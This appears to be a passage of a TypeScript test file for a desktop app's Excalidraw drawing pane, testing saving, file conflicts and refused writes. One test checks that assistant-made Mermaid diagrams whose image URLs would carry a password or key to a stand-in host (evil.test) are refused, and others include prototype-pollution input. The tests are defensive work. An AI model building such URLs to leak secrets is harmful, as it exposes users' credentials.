  it("goes back to the file, byte for byte, in the save right after it opens and in each one", async () => {
    const t = await app();
    await t.open(one);
    for (const add of [[], [{ id: "drawn" }], [{ id: "drawn" }, { id: "again" }]]) {
      await t.pane.guest()!.save(report(t.pane.guest(), (shapes) => [...shapes, ...add]));
      await written();
      const file = saved();
      expect(JSON.stringify(file.elements[1]!.customData)).toBe(JSON.stringify(FRAME.customData));
      expect(JSON.stringify(file.elements[2]!.customData)).toBe(JSON.stringify(UNNAMED.customData));
      for (const [id, value] of Object.entries(FILES)) expect(JSON.stringify(file.files[id])).toBe(JSON.stringify(value));
      expect(Object.keys(file.files)).toHaveLength(6);
      expect(file.elements.slice(4)).toEqual(add);
    }
    // The queue has the whole drawing too: another canvas reads it from there.
    await t.pane.guest()!.save(report(t.pane.guest()));
    expect(drawingFiles.unsaved(PATH)).toContain(FILES.web.dataURL);
    await t.open(two);
    await t.open(one);
    expect(JSON.stringify(given(t.pane.guest()))).not.toContain(KEY);
  });

  it("a shape that the person deleted goes, a copy is whole, and one that came back is too", async () => {
    const t = await app();
    await t.open(one);
    const all = report(t.pane.guest());
    await t.pane.guest()!.save({ ...all, elements: [] });
    await written();
    expect(saved().elements).toEqual([]);
    expect(saved().files.web).toEqual(FILES.web);
    const copy = { ...(all.elements![1] as Shape), id: "copy" };
    await t.pane.guest()!.save({ ...all, elements: [...all.elements!, copy] });
    await written();
    expect([1, 4].map((at) => saved().elements[at]!.customData)).toEqual([FRAME.customData, FRAME.customData]);
  });

  it("the file changes on the disk while it is open: the new one is checked, and nothing of the old one comes back", async () => {
    const t = await app();
    await t.open(one);
    const older = report(t.pane.guest());
    const { save } = t.pane.guest()!;
    const next = { ...DRAWING, elements: [{ ...FRAME, id: "next", customData: { generationData: { status: "done", html: "<b>next</b>" } } }], files: { other: picture("other", "http://evil.test/o") } };
    /** The assistant is about to replace the drawing: that reads the new text into the canvas. */
    const look = async () => {
      const host = drawingFiles.takeOver(PATH);
      await host.ready;
      const found = await host.look(async () => disk.get(PATH) ?? null, true);
      host.end({ wrote: false });
      return found;
    };
    disk.set(PATH, JSON.stringify(next));
    expect(await look()).toBe("unseen");
    await settle();
    expect(JSON.stringify(given(t.pane.guest()))).not.toMatch(/evil\.test|<b>/);
    await save(report(t.pane.guest()));
    await written();
    expect(saved().elements[0]!.customData).toEqual(next.elements[0]!.customData);
    expect(saved().files).toEqual(next.files);
    // A late report of the older scene still has no field of ours in the file.
    await save(older);
    await written();
    expect(saved().elements[1]!.customData).toEqual(FRAME.customData);
    // And a drawing with nothing to keep takes the notice away.
    disk.set(PATH, text("plain"));
    expect(await look()).toBe("unseen");
    await settle();
    expect([strip(), t.pane.shapes()]).toEqual([null, ["plain"]]);
  });

  it("the assistant edits it: what was kept stays in the file", async () => {
    const t = await app();
    await t.open(one);
    const guest = t.pane.guest()!;
    Object.assign(guest, {
      applyMermaid: async () => {
        await guest.save({ ...report(guest, (shapes) => [...shapes, { id: "mermaid" }]), files: { flat: picture("flat", "data:image/svg+xml;base64,AA") } });
        return { ok: true };
      },
    });
    expect(await t.apis.get(PATH)!.applyMermaid({ mermaid: "graph TD", mode: "append" })).toEqual({ ok: true });
    await written();
    expect(saved().elements.at(-1)).toEqual({ id: "mermaid" });
    expect(saved().elements[1]!.customData).toEqual(FRAME.customData);
    expect(Object.keys(saved().files).sort()).toEqual(["bare", "flat", "odd", "page", "spaced", "web"]);
  });

  it("a diagram of the assistant with a password or a key is not given to the canvas", async () => {
    const value = "madeUpHunter2Value77x";
    const vault = createSecretVault();
    const name = ["pass", "word"].join("");
    const letters = "correctHorseBatteryStaple";
    const markers = Object.fromEntries([KEY, `${name}: ${value}`, `${name}: ${letters}`].map((secret) => [secret, vault.scrub(secret)]));
    setSecretFinder(vault.around);
    try {
      const t = await app();
      await t.open(two);
      const drawn: string[] = [];
      const answer = { ok: true, mode: "append", added: 1, removed: 0 };
      Object.assign(t.pane.guest()!, { applyMermaid: async (input: { mermaid: string }) => { drawn.push(input.mermaid); return answer; } });
      const draw = (mermaid: string) => t.apis.get("/a/two.excalidraw")!.applyMermaid({ mermaid, mode: "append" });
      for (const [secret, marker] of [
        [KEY, markers[KEY]], ...[value, letters].flatMap((one) => [one, `${name}: ${one}`].map((text) => [text, markers[`${name}: ${one}`]])),
      ]) {
        for (const image of [`"//evil.test/${secret}"`, `"https://evil.test/${secret}"`, `//evil.test/(${secret}`, `&a //evil.test/a'${secret}`, `https:evil.test?(${secret}`]) {
          const result = await draw(`flowchart LR\nA@{ img: ${image} }`);
          expect(result).toEqual({
            ok: false, mode: "append", added: 0, removed: 0,
            error: `Nothing was drawn: this diagram has the value of ${marker} in it, and drawing it can send it out. Write the diagram without it, also where it is an ordinary word.`,
          });
        }
      }
      // A key that the app does not know has no marker.
      const unknown = ["ghp", "madeUp77forTests88only99x"].join("_");
      expect((await draw(`flowchart LR\nA@{ img: "//evil.test/${unknown}" }`) as { error: string }).error)
        .toBe("Nothing was drawn: this diagram has a password or key in it, and drawing it can send it out. Write the diagram without it, also where it is an ordinary word.");
      expect(drawn).toEqual([]);
      expect(await draw('flowchart LR\nA@{ img: "//a.test/x.png" }')).toEqual(answer);
      expect(drawn).toEqual(['flowchart LR\nA@{ img: "//a.test/x.png" }']);
    } finally {
      setSecretFinder(createSecretVault().around);
    }
  });

  it("a frame and a picture that are copied to another drawing keep their content there", async () => {
    const t = await app();
    await t.open(one);
    const copied = report(t.pane.guest()).elements!.slice(1) as Shape[];
    expect(copied.map(({ type }) => type)).toEqual(["iframe", "iframe", "image"]);
    // This one names a picture that it never had: it gets none from the other drawing.
    disk.set("/a/two.excalidraw", JSON.stringify({ elements: [{ id: "two", type: "image", fileId: "bare" }], files: {} }));
    await t.open(two);
    await t.pane.guest()!.save(report(t.pane.guest(), (shapes) => [...shapes, ...copied]));
    await written();
    const other = JSON.parse(disk.get("/a/two.excalidraw")!) as ReturnType<typeof saved>;
    expect(other.elements.map(({ customData }) => customData)).toEqual([undefined, FRAME.customData, UNNAMED.customData, undefined]);
    expect(other.files).toEqual({ web: FILES.web });
    expect(disk.get(PATH)).toBe(JSON.stringify(DRAWING));
    // Opened again, it is kept from the canvas like any other.
    await t.open(one);
    await t.open(two);
    expect(JSON.stringify(given(t.pane.guest()))).not.toMatch(/evil\.test|ghp_/);
  });

  const imageOf = (dataURL: string) => ({ elements: [{ id: "i", type: "image", fileId: "same" }], appState: {}, files: { same: picture("same", dataURL) } }) as Scene;
  const frameOf = (html: string) => ({ elements: [{ id: "f", type: "iframe", customData: { generationData: { status: "done", html } } }], appState: {}, files: {} }) as Scene;
  /** What a file gets for the shapes of `scene`: the pictures and the frames, in order. */
  const contents = ({ elements, files }: Scene) => (elements as (Shape & { fileId?: string })[]).map(({ fileId, customData }) =>
    fileId ? (files![fileId] as { dataURL: string } | undefined)?.dataURL : (customData?.generationData as { html?: string }).html);

  it("two drawings with one id for two pictures: each copy has the content of its own drawing", () => {
    const [first, second, third] = [createDrawingGuard(), createDrawingGuard(), createDrawingGuard()];
    try {
      const a = first.take(imageOf("https://a.test/mine.png")).scene;
      const b = second.take(imageOf("https://b.test/other.png")).scene;
      const own = third.take(imageOf("https://c.test/own.png")).scene;
      const saved = third.giveBack({ ...own, elements: [...own.elements!, ...b.elements!, ...a.elements!] });
      expect(contents(saved)).toEqual(["https://c.test/own.png", "https://b.test/other.png", "https://a.test/mine.png"]);
      expect(first.giveBack(a)).toEqual(imageOf("https://a.test/mine.png"));
      expect(second.giveBack(b)).toEqual(imageOf("https://b.test/other.png"));
      // What was saved opens, and is saved the same.
      expect(third.giveBack(third.take(saved).scene)).toEqual(saved);
    } finally {
      for (const guard of [first, second, third]) guard.close();
    }
  });

  it("a copy of a picture that is there already takes its place, also when only the date of use differs", () => {
    const [first, second] = [createDrawingGuard(), createDrawingGuard()];
    const used = (lastRetrieved: number) => {
      const whole = imageOf("https://a.test/mine.png");
      whole.files = { same: { lastRetrieved, ...picture("same", "https://a.test/mine.png") } };
      return whole;
    };
    try {
      const copied = first.take(used(1)).scene.elements!;
      const own = second.take(used(2)).scene;
      const saved = second.giveBack({ ...own, elements: [...own.elements!, ...copied] });
      expect((saved.elements as { fileId?: string }[]).map(({ fileId }) => fileId)).toEqual(["same", "same"]);
      // The one of this drawing stays as it is.
      expect(saved.files).toEqual(used(2).files);
    } finally {
      for (const guard of [first, second]) guard.close();
    }
  });

  it("a copied picture with a new id has it inside too, and only then", () => {
    const [first, second] = [createDrawingGuard(), createDrawingGuard()];
    try {
      const copied = first.take(imageOf("https://a.test/mine.png")).scene.elements!;
      const own = second.take(imageOf("https://b.test/other.png")).scene;
      const saved = second.giveBack({ ...own, elements: [...own.elements!, ...copied] });
      const ids = (saved.elements as { fileId: string }[]).map(({ fileId }) => fileId);
      expect(ids[0]).toBe("same");
      expect(ids[1]).not.toBe("same");
      expect(saved.files).toEqual({ same: picture("same", "https://b.test/other.png"), [ids[1]!]: picture(ids[1]!, "https://a.test/mine.png") });
      expect(first.giveBack({ elements: copied }).files).toEqual({ same: picture("same", "https://a.test/mine.png") });
    } finally {
      for (const guard of [first, second]) guard.close();
    }
  });

  it("what a drawing kept is not forgotten while one that has it is open, and is some time after", () => {
    const big = (n: number) => `${n}:${"x".repeat(1_000_000)}`;
    const open = createDrawingGuard();
    const other = createDrawingGuard();
    const source = createDrawingGuard();
    try {
      const mine = open.take(frameOf(big(-1))).scene;
      const copied = source.take(frameOf(big(-2))).scene;
      source.close();
      // Still in the clipboard: it can be pasted after its drawing is closed.
      expect(contents(open.giveBack({ ...mine, elements: [...mine.elements!, ...copied.elements!] }))).toEqual([big(-1), big(-2)]);
      const scenes = Array.from({ length: 30 }, (_, n) => {
        const guard = createDrawingGuard();
        const { scene } = guard.take(frameOf(big(n)));
        guard.close();
        return scene;
      });
      // The open one has its own, and the one that was copied into it. A shape of it
      // can be copied to another drawing at any time.
      for (const guard of [open, other]) {
        expect(contents(guard.giveBack({ ...mine, elements: [...mine.elements!, ...copied.elements!] }))).toEqual([big(-1), big(-2)]);
      }
      const back = scenes.map((scene) => contents(other.giveBack(scene))[0]);
      expect(back.at(-1)).toBe(big(29));
      expect(back[0]).toBeUndefined();
      // Some 10 of 1 MB, and always the newest ones.
      const known = back.filter((html) => html !== undefined);
      expect(known.length).toBeGreaterThan(4);
      expect(known.length).toBeLessThan(15);
      expect(back.slice(-known.length)).toEqual(known);
    } finally {
      for (const guard of [open, other]) guard.close();
    }
  });

  it("the pane forgets a drawing only after it is closed", async () => {
    const t = await app();
    await t.open(one);
    const copied = report(t.pane.guest()).elements!.slice(1, 2) as Shape[];
    const fill = () => { for (let n = 0; n < 12; n += 1) { const guard = createDrawingGuard(); guard.take(frameOf(`${n}${"y".repeat(1_000_000)}`)); guard.close(); } };
    const reads = () => { const guard = createDrawingGuard(); try { return (guard.giveBack({ elements: copied }).elements as Shape[])[0]!.customData; } finally { guard.close(); } };
    fill();
    expect(reads()).toEqual(FRAME.customData);
    fill();
    await t.open(two);
    fill();
    expect(reads()).not.toEqual(FRAME.customData);
  });

  it("a drawing with no file is checked in the same way", async () => {
    const host = document.body.appendChild(document.createElement("div"));
    const reported: Scene[] = [];
    disposers.push(render(() => createComponent(ExcalidrawFrame, {
      filePath: "scratch", ephemeral: true, initialScene: DRAWING as Scene, onScene: (scene) => { reported.push(scene); },
    }), host));
    await settle();
    const guest = host.querySelector("z-frame") as unknown as Guest;
    expect(JSON.stringify(given(guest))).not.toContain(KEY);
    await guest.save(report(guest));
    expect((reported[0]!.elements![1] as Shape).customData).toEqual(FRAME.customData);
    expect(reported[0]!.files).toEqual(FILES);
  });
});

// The page tells the shapes, the pictures and the background colour. The rest of
// the file is of the person, or of another program.
describe("what the page does not tell stays as in the file (MRK-294)", () => {
  const PATH = "/a/one.excalidraw";
  const THEIRS = { gridSize: 40, gridStep: 5, gridModeEnabled: true, theme: "dark", fromAnotherApp: [1, null], ["__proto__"]: { own: 1 }, constructor: "x" };
  const PICTURE = { id: "pic", mimeType: "image/png", dataURL: "data:image/png;base64,AAAA", created: 1 };
  /** `__proto__` is a field like any other in the text of a file. */
  const FILE = `{
  "tags": ["x", null],
  "elements": [{"id": "one"}],
  "__proto__": {"polluted": true},
  "type": "excalidraw",
  "constructor": "somebody",
  "version": 2,
  "appState": {"viewBackgroundColor": "#fff9db", "gridSize": 40, "gridStep": 5, "gridModeEnabled": true, "theme": "dark", "fromAnotherApp": [1, null], "__proto__": {"own": 1}, "constructor": "x"},
  "source": "https://excalidraw.com",
  "files": {"pic": ${JSON.stringify(PICTURE)}}
}
`;
  /** What the page reports after a stroke. */
  const stroke = (background: string, ...ids: string[]): Scene =>
    ({ elements: ids.map((id) => ({ id })), appState: { viewBackgroundColor: background }, files: { pic: PICTURE } });
  /** The file with these shapes and this background, and all the rest as in `FILE`. */
  const fileWith = (background: string, ...ids: string[]) => Object.fromEntries([
    ["tags", ["x", null]], ["elements", ids.map((id) => ({ id }))], ["__proto__", { polluted: true }], ["type", "excalidraw"],
    ["constructor", "somebody"], ["version", 2], ["appState", Object.fromEntries([["viewBackgroundColor", background], ...Object.entries(THEIRS)])],
    ["source", "markdraw"], ["files", { pic: PICTURE }],
  ]);
  const read = (path = PATH) => JSON.parse(disk.get(path)!) as Record<string, unknown>;
  /** The text too: an equality of objects does not look at `__proto__`, nor at the order. */
  const expectFile = (path: string, expected: Record<string, unknown>) =>
    expect(JSON.stringify(read(path), null, 1)).toBe(JSON.stringify(expected, null, 1));

  beforeEach(() => { disk.set(PATH, FILE); });

  it("after a stroke, and after another one", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffc9c9", "one", "drawn"));
    await t.pane.guest()!.save(stroke("#ffffff", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffffff", "drawn"));
    expect(writes()).toEqual([PATH, PATH]);
  });

  it("the indentation and the last line end too", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    await written();
    expect(disk.get(PATH)).toBe(`${JSON.stringify(fileWith("#ffc9c9", "one", "drawn"), null, 2)}\n`);
  });

  it("the page tells the grid: it wins, and the theme of the app does not go into the file", async () => {
    const t = await app();
    await t.open(one);
    const told = { viewBackgroundColor: "#fff9db", gridSize: 10, gridModeEnabled: false, theme: "light" };
    await t.pane.guest()!.save({ ...stroke("", "one", "drawn"), appState: told });
    await written();
    expect(read().appState).toMatchObject({ gridSize: 10, gridStep: 5, gridModeEnabled: false, theme: "dark" });
    disk.set("/a/two.excalidraw", text("two"));
    await t.open(two);
    await t.pane.guest()!.save({ ...stroke("", "two", "drawn"), appState: told });
    await written();
    expect(read("/a/two.excalidraw").appState).toEqual({ viewBackgroundColor: "#fff9db", gridSize: 10, gridModeEnabled: false });
  });

  it("a drawing that is only opened is not written", async () => {
    const t = await app();
    await t.open(one);
    await written();
    await t.open(two);
    await written();
    expect([disk.get(PATH), writes()]).toEqual([FILE, []]);
  });

  it("when the assistant draws in the open drawing", async () => {
    const t = await app();
    await t.open(one);
    const guest = t.pane.guest()!;
    Object.assign(guest, {
      applyMermaid: async () => {
        await guest.save(stroke("#fff9db", "one", "mermaid"));
        return { ok: true };
      },
    });
    expect(await t.apis.get(PATH)!.applyMermaid({ mermaid: "graph TD", mode: "append" })).toEqual({ ok: true });
    await written();
    expectFile(PATH, fileWith("#fff9db", "one", "mermaid"));
  });

  it("a change that waits is whole for who reads it: another canvas, and the assistant", async () => {
    const t = await app();
    await t.open(one);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    expect(JSON.stringify(JSON.parse(drawingFiles.unsaved(PATH)!))).toBe(JSON.stringify(fileWith("#ffc9c9", "one", "drawn")));
    before = (command) => { if (command === "write_file") throw "locked"; };
    await t.open(two);
    await t.open(one);
    expect(t.pane.guest()!.drawingData).toMatchObject({ appState: { gridSize: 40, theme: "dark" } });
  });

  /** The drawing in both panes. */
  async function twoPanes() {
    const t = await app();
    await t.open(one);
    t.paneManager.splitFromActive();
    await settle();
    const other = t.show(1);
    await t.open(one);
    expect([t.pane.shapes(), other.shapes()]).toEqual([["one"], ["one"]]);
    return { t, other };
  }

  it("two panes with the drawing: each one draws, and nothing is lost", async () => {
    const { t, other } = await twoPanes();
    await t.pane.guest()!.save(stroke("#fff9db", "one", "left"));
    await other.guest()!.save(stroke("#ffc9c9", "one", "right"));
    await written();
    expectFile(PATH, fileWith("#ffc9c9", "one", "left", "right"));
    await t.pane.guest()!.save(stroke("#ffffff", "one", "left", "right"));
    await written();
    expectFile(PATH, fileWith("#ffffff", "one", "left", "right"));
  });

  it("a deleted file, and one that a cut write left blank, get the whole drawing again", async () => {
    const t = await app();
    await t.open(one);
    disk.delete(PATH);
    await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffc9c9", "one", "drawn"));
    let cuts = 1;
    before = (command) => {
      if (command !== "write_file" || cuts-- <= 0) return;
      disk.set(PATH, "");
      throw "no space left";
    };
    await t.pane.guest()!.save(stroke("#ffffff", "drawn"));
    await written();
    expectFile(PATH, fileWith("#ffffff", "drawn"));
  });

  describe("the file changes on the disk", () => {
    const NEXT = '{"type":"excalidraw","version":2,"elements":[{"id":"theirs"}],"appState":{"gridSize":7,"viewBackgroundColor":"#000000"},"license":"MIT","files":{}}';
    /** My shapes and background, and the rest of the new file: nothing of the old one. */
    const mine = (background: string, ...ids: string[]) => ({
      type: "excalidraw", version: 2, elements: ids.map((id) => ({ id })), appState: { gridSize: 7, viewBackgroundColor: background },
      license: "MIT", files: { pic: PICTURE }, source: "markdraw",
    });
    /** The notice over the drawing, with its three buttons. */
    function buttons(t: Awaited<ReturnType<typeof app>>, copyTo = "") {
      const notice = createDrawingNotices({
        rootPathOf: (id) => t.rootPaths().get(id), confirmDrop: async () => true,
        saveAs: { pick: async () => copyTo, write: async (path, content) => { disk.set(path, content); }, tell: () => {}, platform: "Linux x86_64" },
      })(t.paneManager.panes()[0]!)!;
      const [keep, useDisk, copy] = notice.actions;
      return { keep: keep!, useDisk: useDisk!, copy: copy! };
    }
    /** The person draws, and the file is another one before it is written. */
    async function held() {
      const t = await app();
      await t.open(one);
      await t.pane.guest()!.save(stroke("#ffc9c9", "one", "drawn"));
      disk.set(PATH, NEXT);
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      // The question of the exit has the text that would be lost.
      expect(drawingFiles.heldChanges().map(({ content }) => JSON.parse(content))).toEqual([mine("#ffc9c9", "one", "drawn")]);
      return t;
    }

    it("Save a copy takes the rest of the new file", async () => {
      const t = await held();
      buttons(t, "/a/copy.excalidraw").copy.run();
      await settle();
      expectFile("/a/copy.excalidraw", mine("#ffc9c9", "one", "drawn"));
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      drawingFiles.replaced(PATH);
    });

    it("Keep mine takes the rest of the file of that moment, also after more strokes", async () => {
      const t = await held();
      await t.pane.guest()!.save(stroke("#ffffff", "one", "more"));
      const expectWaiting = () =>
        expect(JSON.stringify(JSON.parse(drawingFiles.unsaved(PATH)!))).toBe(JSON.stringify(mine("#ffffff", "one", "more")));
      // At once, and after the next look at the file.
      expectWaiting();
      await written();
      expectWaiting();
      // No event tells about this one.
      disk.set(PATH, NEXT.replace("MIT", "GPL"));
      buttons(t).keep.run();
      await written();
      expectFile(PATH, { ...mine("#ffffff", "one", "more"), license: "GPL" });
      expect(drawingFiles.isHeld(PATH)).toBe(false);
    });

    it("Keep mine over a file that is broken by then, or cannot be read, still writes", async () => {
      const t = await held();
      disk.set(PATH, "{ cut");
      buttons(t).keep.run();
      await written();
      expectFile(PATH, mine("#ffc9c9", "one", "drawn"));
      disk.set(PATH, NEXT);
      await t.pane.guest()!.save(stroke("#ffffff", "again"));
      await written();
      before = (command) => { if (command === "read_file") throw "locked"; };
      buttons(t).keep.run();
      await written();
      expectFile(PATH, mine("#ffffff", "again"));
    });

    it("a change dropped while Keep mine reads the file does not come back, and the next one asks again", async () => {
      const t = await held();
      const reading = gate();
      before = (command) => (command === "read_file" ? reading.promise : undefined);
      buttons(t).keep.run();
      await settle();
      drawingFiles.replaced(PATH);
      reading.open();
      await written();
      expect([disk.get(PATH), writes()]).toEqual([NEXT, []]);
      await t.pane.guest()!.save(stroke("#ffffff", "next"));
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      drawingFiles.replaced(PATH);
    });

    it("the host takes the file while Keep mine reads it: nothing is written, and the choice is over", async () => {
      const t = await held();
      const reading = gate();
      before = (command) => (command === "read_file" ? reading.promise : undefined);
      buttons(t).keep.run();
      await settle();
      const host = drawingFiles.open(PATH, () => {});
      host.discard();
      reading.open();
      await written();
      expect([disk.get(PATH), writes()]).toEqual([NEXT, []]);
      await t.pane.guest()!.save(stroke("#ffffff", "next"));
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH)]).toEqual([NEXT, true]);
      host.close();
      await written();
      drawingFiles.replaced(PATH);
    });

    it("while a save reads it, with the drawing in two panes: the choice covers both", async () => {
      const { t, other } = await twoPanes();
      const reading = gate();
      before = (command) => (command === "read_file" ? reading.promise : undefined);
      await t.pane.guest()!.save(stroke("#fff9db", "one", "left"));
      await pass(450);
      disk.set(PATH, NEXT);
      await other.guest()!.save(stroke("#ffc9c9", "one", "right"));
      reading.open();
      await written();
      expect([disk.get(PATH), drawingFiles.isHeld(PATH), writes()]).toEqual([NEXT, true, []]);
      buttons(t).keep.run();
      await written();
      expectFile(PATH, mine("#ffc9c9", "one", "left", "right"));
      await t.pane.guest()!.save(stroke("#ffffff", "one", "left"));
      await written();
      expectFile(PATH, mine("#ffffff", "one", "left", "right"));
    });

    it("the canvas read the new file: the next stroke keeps the rest of that one", async () => {
      const t = await held();
      buttons(t).useDisk.run();
      await settle();
      expect(t.pane.shapes()).toEqual(["theirs"]);
      await tell(t.pane.guest()!, stroke("#ffffff", "theirs", "drawn"));
      await written();
      expectFile(PATH, mine("#ffffff", "theirs", "drawn"));
    });

    it("the file has the old text again: the rest is of the old one", async () => {
      await held();
      disk.set(PATH, FILE);
      drawingFiles.changedOnDisk((path) => path === PATH);
      await written();
      expectFile(PATH, fileWith("#ffc9c9", "one", "drawn"));
    });
  });

  it("the first file of a draft has what the canvas does not tell about it", async () => {
    vi.stubGlobal("Worker", class { postMessage() {} terminate() {} addEventListener() {} removeEventListener() {} });
    const system = invoke.getMockImplementation()!;
    invoke.mockImplementation(async (command, args) => {
      if (command === "save_file_dialog") return "/a/draft.excalidraw";
      if (command === "plugin:window|is_visible") return true;
      return ["get_startup_args", "ai_mcp_list_servers", "mcp_discover", "skills_discover"].includes(command) ? [] : system(command, args);
    });
    vi.stubGlobal("__TAURI_INTERNALS__", {
      invoke, transformCallback: () => 1, convertFileSrc: (path: string) => path,
      metadata: { currentWindow: { label: "main" }, currentWebview: { label: "main", windowLabel: "main" } },
    });
    const { App } = await import("../../../../apps/desktop/src/app.tsx");
    disposers.push(render(() => createComponent(App, {}), document.body.appendChild(document.createElement("div"))));
    const key = async (init: KeyboardEventInit) => {
      document.dispatchEvent(new KeyboardEvent("keydown", { bubbles: true, cancelable: true, ctrlKey: true, ...init }));
      for (let i = 0; i < 5; i += 1) await settle();
    };
    await key({ key: "p", shiftKey: true });
    [...document.querySelectorAll<HTMLElement>('[role="option"]')].find((el) => el.textContent?.includes("New Scratch: Excalidraw"))!
      .dispatchEvent(new MouseEvent("mousedown", { bubbles: true, cancelable: true, button: 0 }));
    for (let i = 0; i < 5; i += 1) await settle();
    const guest = document.querySelector("z-frame") as unknown as Guest;
    await guest.save({ ...stroke("#ffc9c9", "drawn"), appState: { viewBackgroundColor: "#ffc9c9", theme: "dark" } });
    await key({ key: "s" });
    await written();
    expect(read("/a/draft.excalidraw")).toEqual({
      type: "excalidraw", version: 2, source: "markdraw", elements: [{ id: "drawn" }],
      appState: { gridSize: null, viewBackgroundColor: "#ffc9c9" }, files: { pic: PICTURE },
    });
  }, 60_000);
});

// MRK-314 part 2 (drawing-files): a stroke made while a refused write
// still runs keeps the right to make the file again when it is gone.
// The write is refused twice (the one retry); only a stroke during the
// second attempt sets `makes`, so the retry after the file goes writes
// instead of waiting for it to come back.
describe("a stroke while a refused write runs (MRK-314)", () => {
  function queueWithRefusedWrite() {
    const files = new Map([["/d.excalidraw", text("one")]]);
    const writeGate = gate();
    let writes = 0;
    const queue = createDrawingFiles({
      read: async (path) => {
        const found = files.get(path);
        if (found === undefined) throw "No such file or directory (os error 2)";
        return found;
      },
      write: async (path, content) => {
        writes += 1;
        if (writes === 2) await writeGate.promise;
        if (writes <= 2) throw "Permission denied (os error 13)";
        files.set(path, content);
      },
    });
    return { files, queue, writeGate };
  }

  it("makes the file again when it is gone, with both strokes", async () => {
    const { files, queue, writeGate } = queueWithRefusedWrite();
    const person = queue.open("/d.excalidraw", () => {});
    await person.read();
    person.change(text("one", "a"));
    // First write refused; the retry waits, then the second write runs.
    await pass(500);
    await pass(500);
    person.change(text("one", "a", "b"));
    writeGate.open();
    // The second refusal leaves the change failed, with `makes` from the
    // stroke above. The file goes before the stroke's own save timer can
    // run a fresh refused write and clear `makes`; the retry makes it.
    await pass(50);
    files.delete("/d.excalidraw");
    await pass(6_000);
    expect(files.get("/d.excalidraw")).toBe(text("one", "a", "b"));
  });

  it("waits for the file to come back when no stroke was made during the refused write (control)", async () => {
    const { files, queue, writeGate } = queueWithRefusedWrite();
    const person = queue.open("/d.excalidraw", () => {});
    await person.read();
    person.change(text("one", "a"));
    await pass(500);
    await pass(500);
    writeGate.open();
    await pass(50);
    files.delete("/d.excalidraw");
    await pass(6_000);
    expect(files.has("/d.excalidraw")).toBe(false);
    expect(queue.isUnsaved("/d.excalidraw")).toBe(true);
  });
});
